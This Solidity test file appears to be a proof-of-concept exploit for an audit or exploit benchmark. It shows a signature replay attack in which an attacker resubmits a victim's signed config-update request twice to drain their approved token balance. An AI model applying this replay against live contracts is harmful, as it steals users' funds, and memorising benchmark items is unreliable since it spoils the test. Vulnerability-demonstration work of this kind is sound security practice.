// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L06_r1 is ExhibitHarness {
    address internal victim;
    bytes32 internal vProject;
    bytes32 internal vRequest;
    string internal updatedConfig;
    bytes internal sig;
    uint256 internal constant COST = 100e18;

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);

        _setupProtocol();
        _setupVictim(pk);

        _victim(victim);
        _attacker(address(0xB0B));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        vm.warp(block.timestamp + 3 days);

        uint256 beforeBal = mockToken.balanceOf(victim);
        address attacker = address(0xB0B);

        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), vProject, vRequest, updatedConfig, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), vProject, vRequest, updatedConfig, sig
        );
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, COST * 2, "signature replay did not drain victim");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupVictim(uint256 pk) private {
        mockToken.mint(victim, COST * 10);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vProject = keccak256("victim-project-replay");
        vRequest = blueprint.createAgentWithToken(
            vProject,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );
        vm.stopPrank();

        updatedConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            vProject, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }
}
